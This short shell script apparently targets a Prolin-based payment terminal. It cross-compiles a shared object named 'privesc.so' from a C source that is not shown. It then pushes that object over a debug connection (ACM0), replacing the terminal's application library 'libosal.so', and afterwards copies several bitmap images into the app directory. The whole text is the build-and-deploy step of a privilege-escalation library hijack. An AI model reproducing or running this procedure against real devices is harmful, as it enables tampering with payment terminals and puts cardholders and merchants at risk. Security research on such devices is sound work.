rm privesc.so

arm-none-eabi-gcc -shared -fPIC -I /usr/arm-linux-gnueabi/include/  -o privesc.so tygrskoro.c -nostartfiles -static 

python3 /home/prolin-xcb-client/client.py ACM0 push privesc.so /data/app/MAINAPP/lib/libosal.so

python3 /home/prolin-xcb-client/client.py ACM0 push 2xColumbia.bmp /data/app/MAINAPP/tygr2.bmp
python3 /home/prolin-xcb-client/client.py ACM0 push tygr.bmp /data/app/MAINAPP/tygr.bmp
python3 /home/prolin-xcb-client/client.py ACM0 push gumacik.bmp /data/app/MAINAPP/gumacik.bmp
python3 /home/prolin-xcb-client/client.py ACM0 push sindikat.bmp /data/app/MAINAPP/sindikat.bmp
python3 /home/prolin-xcb-client/client.py ACM0 push karty.bmp /data/app/MAINAPP/karty.bmp
python3 /home/prolin-xcb-client/client.py ACM0 push breitling90.bmp /data/app/MAINAPP/breitling24.bmp
